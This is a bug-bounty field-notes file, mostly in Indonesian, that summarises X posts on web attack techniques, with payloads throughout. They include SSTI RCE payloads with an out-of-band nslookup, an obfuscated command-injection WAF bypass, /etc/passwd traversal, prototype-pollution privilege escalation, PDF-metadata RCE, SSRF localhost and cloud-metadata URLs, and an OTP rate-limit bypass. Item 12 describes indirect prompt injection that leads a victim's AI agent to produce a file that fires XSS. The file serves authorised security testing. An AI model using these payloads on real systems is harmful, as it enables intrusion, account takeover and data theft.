# FIELD TIPS — 2026-11 (X / bug-hunter write-ups)

> **Tujuan:** menyimpan tips lapangan terbaru dari write-up/thread X yang sudah
> diverifikasi aksesnya (teks + gambar), lengkap dengan **fase pemakaian** dan
> skill tujuan. File ini adalah sumber sitasi; payload operasional ada di
> `security-arsenal` dan skill kelas terkait.
>
> **Diambil:** 2026-11-21 (UTC). Konten X dapat berubah/dihapus; kutipan di
> bawah adalah ringkasan faktual, bukan reproduksi penuh.
>
> **Aturan:** hanya target authorized; PoC benign; read-only untuk data user
> lain; jangan spam OTP/rate-limit; jangan kirim payload destruktif.

## Peta sumber → fase → skill

| # | Sumber | Topik | Fase | Skill tujuan |
|---|---|---|---|---|
| 1 | [@CyberMehul — SSTI Recon to RCE](https://x.com/CyberMehul/status/2123749699052327394) | SSTI sinks, polyglot, blind/OOB, RCE matrix, WAF bypass | Phase 2–4 | **`hunt-ssti`** (baru), `web2-vuln-classes` §14, `security-arsenal` |
| 2 | [@A_Wa3r — WAF evasion](https://x.com/A_Wa3r/status/2123600884080980257) | Command injection obfuscation: backslash + `$IFS` + hex + wildcard | Phase 3–4 | **`hunt-parser-bypass`** §3, `security-arsenal`, `hunt-antibot` |
| 3 | [@aacle_ — weird chars WAF](https://x.com/aacle_/status/2123409665841418568) | Detection-side: normalize before match; mixed-encoding signal | Phase 3–4 | `hunt-parser-bypass` §3, `hunt-antibot` |
| 4 | [@intigriti — OTP lock bypass](https://x.com/intigriti/status/2123357627925094670) | Email normalization variants → fresh OTP attempts | Phase 3–4 | **`hunt-parser-bypass`** §4, `web2-vuln-classes` §19, `credential-attack` |
| 5 | [@taylorjacqhawk — `.css` 401 bypass](https://x.com/taylorjacqhawk/status/2122884620316475827) | `?refID=1/.css` → 200 + mass PII | Gate 401/403 (M12) | **`hunt-parser-bypass`** §1, `hunt-checklist` M12, `security-arsenal` |
| 6 | [@BRuteLogic — SS prototype pollution polyglot](https://x.com/BRuteLogic/status/2122692483754979435) | `__proto__` + `constructor.prototype`, `path` cookie, `isAdmin`, session forgery | Phase 3–4 | **`hunt-parser-bypass`** §5, `hunt-nodejs` Phase 2–3, `web2-vuln-classes` §12 |
| 7 | [@SirBagoza — `/.&./` traversal](https://x.com/SirBagoza/status/2122866976183710164) | `/.&./.&./.../etc/passwd` → 200 | Phase 3–4 | **`hunt-parser-bypass`** §2, `security-arsenal`, `web2-vuln-classes` §23 |
| 8 | [@darkshadow2bd — RCE via PDF metadata](https://x.com/darkshadow2bd/status/2122229634125426943) | Metadata/description/filename → PDF engine RCE | Phase 3–4 | **`hunt-parser-bypass`** §6, `web2-vuln-classes` §9, `input-validation` |
| 9 | [@Bugcrowd — Google Tag Manager secrets](https://x.com/Bugcrowd/status/2121578654031380504) | GTM ID → `gtm.js` → hidden subdomains, sensitive URLs, secrets | Phase 2 (recon) | `web2-recon` JS analysis, `hunt-source-leak` Phase 8 |
| 10 | [@WebSecAcademy — SSRF localhost encodings](https://x.com/WebSecAcademy/status/2119162980579344420) | decimal/octal/hex/shorthand/subnet → 127.0.0.1 | Phase 3 (SSRF / M5) | `web2-vuln-classes` §4, `hunt-parser-bypass` §6b, `security-arsenal` |
| 11 | [@hakluke — nip.io SSRF](https://x.com/hakluke/status/2118664555114951019) | `<anything>.<IP>.nip.io` resolves to IP | Phase 3 (SSRF / M5) | `hunt-parser-bypass` §6b, `web2-vuln-classes` §4 |
| 12 | [@p0psec — indirect PI → XSS](https://x.com/p0psec/status/2118458397729473017) | Host JSON → victim agent makes PPT → alert() | Phase 3–4 (LLM / ASI09) | `web2-vuln-classes` §11, `argus` |
| 13 | [@GodfatherOrwa — Google API key ≠ Low](https://x.com/GodfatherOrwa/status/2107789534251438481) | Identity Toolkit signUp + domain-trust without verify → P1 | Phase 2–4 (secret impact) | `hunt-source-leak` Phase 9, `hunt-spa-api`, `bug-bounty` |

---

## 1. @CyberMehul — SSTI from Recon to RCE

**Sumber:** <https://x.com/CyberMehul/status/2123749699052327394> (2026-11-20).
5 gambar: recon sinks → fingerprint tree → blind detection → RCE matrix →
WAF bypass.

### High-value sinks

Jangan semprot `{{7*7}}` ke search bar. Cari **dynamic server-side rendering**:

1. **Custom email & notification builders** — invite subject, signature,
   campaign body.
2. **PDF / invoice / report exporters** — billing address, company name,
   receipt note.
3. **Legacy SSR & CMS page builders** — custom themes, bio pages, 404/error
   routes.
4. **Webhook & workflow formatters** — Slack/Jira payload templates, CSV
   headers.
5. **AI prompt / agent wrapper fields** — custom system instructions using
   Jinja2/Liquid.

**Recon signal:** UI hints like “Use `{{first_name}}` to personalize” =
instant target.

### Universal probe & fingerprint

```
${{<%[%'"}}%\
```

| Payload | Result | Engine |
|---|---|---|
| `${7*7}` | 49 | FreeMarker, Velocity, Thymeleaf, Smarty, Mako |
| `{{7*7}}` | 49 | Jinja2 / Twig (ambiguous) |
| `{{7*'7'}}` | 7777777 | Jinja2 (Python string multiplication) |
| `{{7*'7'}}` | 49 | Twig (PHP numeric coercion) |
| `<%= 7*7 %>` | 49 | ERB / EJS |
| `#{7*7}` | 49 | Ruby Slim / Pug / Mako |
| `*{7*7}` | 49 | Spring Thymeleaf |

**False positive:** `{{7*7}}` in Angular/Vue SPA = CSTI (client-side), not
SSTI.

### Blind SSTI

- Escape: `}}}{{7*7}}{{`
- Time-based: `{{range(10000000)|list}}` (Jinja2),
  `#set($x=1..9999999)` (Velocity).
- DNS/HTTP OOB: `{{''.__class__.__mro__[1].__subclasses__()[X]('nslookup id.oast.pro',shell=True)}}`.
- Error oracle: `{{1/0}}` → 500 `ZeroDivisionError`.
- Check your own inbox on password-reset & team-invite templates (async
  workers return 202; body is not proof).

### RCE matrix

| Engine | Payload |
|---|---|
| Jinja2 | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| Twig | `{{['id']|filter('system')}}` |
| FreeMarker | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| EJS/Pug | `<%= process.mainModule.require('child_process').execSync('id') %>` |
| ERB | `<%= `id` %>` / `<%= IO.popen('id').readlines() %>` |

POC rule: benign commands (`id`, `whoami`, `hostname`) or read
`/etc/passwd`.

### Sandbox/WAF bypass (Jinja2)

Blocked: `__init__`, `os`, `popen`.

```jinja
{{cycler|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')['os']['popen']('id')|attr('read')()}}
```

Or move blocked strings to a query param:

```
?c=__init__
{{cycler|attr(request.args.c)}}
```

→ 200 OK `uid=33(www-data)`.

**Integrasi:** skill baru **`hunt-ssti`** (alur lengkap); ringkasan di
`web2-vuln-classes` §14; payload di `security-arsenal` §SSTI.

---

## 2–3. @A_Wa3r + @aacle_ — WAF evasion with weird chars

**Sumber:** <https://x.com/A_Wa3r/status/2123600884080980257> (2026-11-20);
<https://x.com/aacle_/status/2123409665841418568> (2026-11-19).

Baseline:

```
/submit?param=cat%20/etc/passwd        → 403
```

Bypass:

```
/submit?param=e\c\h\o$IFS-e$IFS'\x63\x61\x74\x20\x2F\x65\x74\x63\x2F\x70\x61\x73\x73\x77\x64'|/???/\b**\h
→ 200 + /etc/passwd
```

Shell reconstruction: `echo -e 'cat /etc/passwd' | /bin/bash`
(`e\c\h\o`→`echo`, `$IFS`→space, hex→command, `/???/\b**\h`→`/bin/bash`).

**Defense-side (aacle_):** don’t match raw strings — normalize first, then
detect. Quick checks: decode repeatedly until stable; flag mixed-encoding or
repeated escape sequences; allowlist expected param formats. This explains why
raw-string WAFs miss the payload and why encoding variants are worth trying.

**Integrasi:** `hunt-parser-bypass` §3; payload di `security-arsenal`
§Command Injection; catatan WAF di `hunt-antibot`.

---

## 4. @intigriti — OTP lock bypass via email normalization

**Sumber:** <https://x.com/intigriti/status/2123357627925094670> (2026-11-19).

> Rate limiter counts the raw email string, while account lookup normalizes
> it. Each variant can give fresh attempts.

Variants:

```
victim(1)@example.com      # () comment, ignored
victim(x9)@example.com     # () comment, ignored
victim+1@example.com       # plus tag, ignored
v.i.c.t.i.m@example.com    # dots, ignored
VICTIM@example.com         # case, ignored
```

5 strings the limiter has never seen → 5 fresh quotas; all resolve to
`victim@example.com`.

**Integrasi:** `hunt-parser-bypass` §4; `web2-vuln-classes` §19 Pattern 1;
`credential-attack` (rate-limit discipline). Bounded attempts only.

---

## 5. @taylorjacqhawk — static-extension 401 bypass

**Sumber:** <https://x.com/taylorjacqhawk/status/2122884620316475827>
(2026-11-18).

```
/UserInfo.aspx?refID=1        → 401
/UserInfo.aspx?refID=1/.css   → 200
```

Mass PII disclosure. The auth filter sees a `.css` static asset; the router
still processes `UserInfo.aspx?refID=1`.

**Integrasi:** `hunt-parser-bypass` §1; `hunt-checklist` M12; varian
`security-arsenal` §401/403.

---

## 6. @BRuteLogic — Server-Side Prototype Pollution Polyglot

**Sumber:** <https://x.com/BRuteLogic/status/2122692483754979435>
(2026-11-17). Blog: `brutelogic[.]net`.

```json
{"__proto__":{"path":"/brutepp","brutepp":"brutepp","isAdmin":true,"role":"admin"},"constructor":{"prototype":{"path":"/brutepp","brutepp":"brutepp","isAdmin":true,"role":"admin"}}}
```

Breakdown:

1. `path` pollutes cookie `Path` → unique string in a header, zero false
   positives.
2. `brutepp` junk key → if it surfaces in a response where it has no business
   (`for..in` copy or rendered page), confirmed.
3. Two write paths: `__proto__` and `constructor.prototype`; strip one, the
   other still lands. Most filters only know `__proto__`.
4. `isAdmin`/`role` → gated endpoint flips from public to admin, no second
   request.
5. Unknown token in a plain-object store like `sessions[token]` misses the
   real keys and hits the prototype → pollute that key with a session object
   and forge identity.

Root: `merge(config, req.body)` deep-merge. CVE-2019-7609 (Kibana, CVSS 10)
shows the ceiling.

**Integrasi:** `hunt-parser-bypass` §5; `hunt-nodejs` Phase 2–3;
`web2-vuln-classes` §12 Prototype Pollution.

---

## 7. @SirBagoza — `/.&./` path traversal

**Sumber:** <https://x.com/SirBagoza/status/2122866976183710164> (2026-11-18).

```
GET /../../../../../../etc/passwd          → 400 Bad Request
GET /.&./.&./.&./.&./.&./etc/passwd        → 200 OK + root:x:0:0:...
```

Empirical bypass: classic traversal is blocked; dot-ampersand segments are
normalized by the target parser. Treat as a path-normalization differential
and test variants (`%26`, `%2e`, `..;/`, `....//`, overlong UTF-8).

**Integrasi:** `hunt-parser-bypass` §2; `security-arsenal` §Path Traversal;
`web2-vuln-classes` §23.

---

## 8. @darkshadow2bd — RCE via PDF metadata

**Sumber:** <https://x.com/darkshadow2bd/status/2122229634125426943>
(2026-11-16).

Developers focus on file-extension sanitization; metadata, description,
filename, etc. are often ignored. Make the response error, fuzz payloads,
test blind payloads → RCE.

Observed request:

```http
POST /forms/pdfengines/metadata/write HTTP/2
Content-Type: multipart/form-data; boundary=...

--...
Content-Disposition: form-data; name="files"; filename="dark.pdf"
Content-Type: application/pdf
%PDF-1.4
...
--...
Content-Disposition: form-data; name="metadata"

{"Title":"...","n-Title":${PDFVersion};${_=qx(id)}"}
--...
```

Response PDF metadata: `uid=1001(gotenberg) gid=1001(gotenberg)
groups=1001(gotenberg)` = RCE (Gotenberg PDF engine).

**Integrasi:** `hunt-parser-bypass` §6; `web2-vuln-classes` §9 (File Upload);
`input-validation` (metadata/description/filename fields).

---

## 9. @Bugcrowd (by @bsysop) — Google Tag Manager secrets

**Sumber:** <https://x.com/Bugcrowd/status/2121578654031380504> (2026-11-14).

- GTM allows developers to do clever JavaScript management; during JS code
  review you can’t skip it.
- Check the HTML of your target and find the GTM ID
  (`GTM-XXXXXXX`).
- Open `https://www.googletagmanager.com/gtm.js?id=GTM-XXXXXXX` and inspect
  the additional JavaScript files. You can find **secrets, hidden subdomains,
  sensitive URLs, and much more**.
- Example from the screenshots: `GTM-TLTHSGL` → `gtm.js` contains regex
  patterns for `seagate.com` subdomains (`support2`, `knowledge`, `myportal`,
  `blog`, `insider`, `computex`, `nbg`, `datapulse`, `solutions`, `data`,
  `products`, `storage`, `raid`, etc.) and internal paths.

**Integrasi:** `web2-recon` §JS Analysis (GTM subsection); `hunt-source-leak`
Phase 8 (GTM/third-party tag analysis).

---


## 10. @WebSecAcademy — SSRF localhost encodings

**Sumber:** <https://x.com/WebSecAcademy/status/2119162980579344420> (2026-11-07).
PortSwigger Web Security Academy. Lab: https://portswigger.net/web-security/ssrf

Filter yang memblokir `127.0.0.1` dan `localhost` sering kalah pada:

```
2130706433          # decimal
017700000001        # packed octal (satu integer, bukan 0177.0.0.1)
127.1               # shorthand
127.0.0.0           # subnet tricks
0x7f000001          # packed hex
```

Semua me-resolve ke localhost. Banyak blocklist hanya match string dotted.

**Integrasi:** `web2-vuln-classes` §4 (tabel + subsection); `security-arsenal`
§SSRF; `hunt-parser-bypass` §6b; checklist M5. Teknik 11 yang sudah ada
**tetap** — ini pelengkap packed/subnet.

---

## 11. @hakluke — nip.io wildcard DNS for SSRF

**Sumber:** <https://x.com/hakluke/status/2118664555114951019> (2026-11-06).

https://nip.io/ — `<anything>.<IP>.nip.io` me-resolve ke `<IP>`:

```
https://1.1.1.1.nip.io/     → 1.1.1.1
http://127.0.0.1.nip.io/    → 127.0.0.1
http://169.254.169.254.nip.io/latest/meta-data/
http://foo.10.0.0.5.nip.io/
```

Berguna saat filter **allowlist hostname** / memblokir literal IP. Bukan DNS
rebinding (TTL flip); ini wildcard DNS statis. Varian: `sslip.io`, `xip.io`.

**Integrasi:** `hunt-parser-bypass` §6b (hostname vs IP); `web2-vuln-classes` §4;
`security-arsenal` §SSRF; checklist M5.

---

## 12. @p0psec — Indirect prompt injection → XSS

**Sumber:** <https://x.com/p0psec/status/2118458397729473017> (2026-11-05).
Penulis: baru dilaporkan; perlakukan sebagai **teknik**, bukan finding siap salin.

```
1. Host a .json that contains a malicious payload
2. Ask victim to create a .ppt slide of the data in <hostedJsonUrl>
3. Victim prompts agent and opens .ppt
4. alert() fires
```

Ini ASI09 (AI-generated content trusted uncritically) + stored XSS second-order.
Uji di sesi sendiri dulu; cross-user butuh akun kedua. Canary
`poc-security-ai-xss_<ts>`. Self-inject tanpa korban = N/A.

**Integrasi:** `web2-vuln-classes` §11 (subsection baru) + XSS chains; `argus`
LLM chain; checklist M11.

---

## 13. @GodfatherOrwa — Google API key is not always Low

**Sumber:** <https://x.com/GodfatherOrwa/status/2107789534251438481> (2026-10-07).
2 gambar Bugcrowd (PII/target di-redact di sumber):

1. “Valid High Role API Key … To Access To CMS API Calls, Create Account”
   — VRT Authentication Bypass, P1, status Triaged / Expedited triage.
2. “Critical: Auth Bypass … as Admin — Leads to Access and Control of All Users”
   — VRT Authentication Bypass, P1, **Resolved**, reward **$4,500**.

Firebase / Google Identity Toolkit: leaked `AIza` key dapat memakai
`accounts:signUp` langsung. Jika aplikasi percaya pengguna berdasarkan
**domain email** dan tidak memverifikasi kepemilikan, attacker membuat akun
`@org.com`, dapat `idToken`, masuk area internal.

```bash
# Hanya email yang kamu kontrol. Prefix poc-security-<ts>.
curl -sk -X POST \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=AIza..." \
  -H "Content-Type: application/json" \
  -d '{"email":"poc-security-<ts>@YOURDOMAIN","password":"Test12345!","returnSecureToken":true}'
```

Key-nya mungkin Low. Dampak di belakangnya (unauth registration, auth bypass,
internal access) bisa High/Critical. `CONFIGURATION_NOT_FOUND` = bukan Auth API.

**Integrasi:** `hunt-source-leak` Phase 9; `hunt-spa-api` anti-pattern;
`bug-bounty` Firebase; `triage-validation` / `security-arsenal` conditionally
valid; checklist M6.

## Penempatan fase (ringkas)

| Fase | Yang dipakai dari file ini |
|---|---|
| Phase 0–2 (recon & inventory) | GTM ID → `gtm.js`; SSTI sink inventory (email/PDF/webhook/AI); recon signal `{{first_name}}`; harvest `AIza` keys |
| Phase 3 (sweep) | SSTI polyglot/fingerprint; blind OOB; static-extension 401; `/.&./`; command obfuscation; OTP variants; prototype pollution polyglot; PDF metadata; SSRF packed encodings + `nip.io`; Identity Toolkit probe; indirect PI → generated-file XSS |
| Phase 4 (validasi/exploit) | SSTI RCE matrix + WAF bypass; prototype pollution payoff; PDF RCE proof; rate-limit bypass impact; SSRF internal/metadata; AIza domain-trust ATO; AI-generated XSS on victim |
| Phase 5 (report) | sitasi sumber, kontrol vs exploit, bounded proof, severity |

## Caveat

- Thread X bisa berupa klaim tanpa write-up lengkap. Di repo ini statusnya
  **lead/teknik**, bukan finding. Wajib control → exploit → bukti.
- Jangan mengklaim mekanisme internal (`/.&./`, `?refID=1/.css`) tanpa source;
  cukup bukti perilaku + kontrol.
- Jangan brute-force OTP massal; buktikan counter terpisah dengan beberapa
  percobaan.
- Jangan unggah file yang bisa dieksekusi user lain; gunakan file minimal dan
  akun sendiri.
- `AIza` / Identity Toolkit: hanya email yang kamu kontrol; jangan enumerasi
  karyawan; jangan klaim key saja tanpa bukti `idToken` + akses.
- nip.io/sslip.io: OOB/internal proof bounded; jangan scan metadata cloud di
  luar scope.
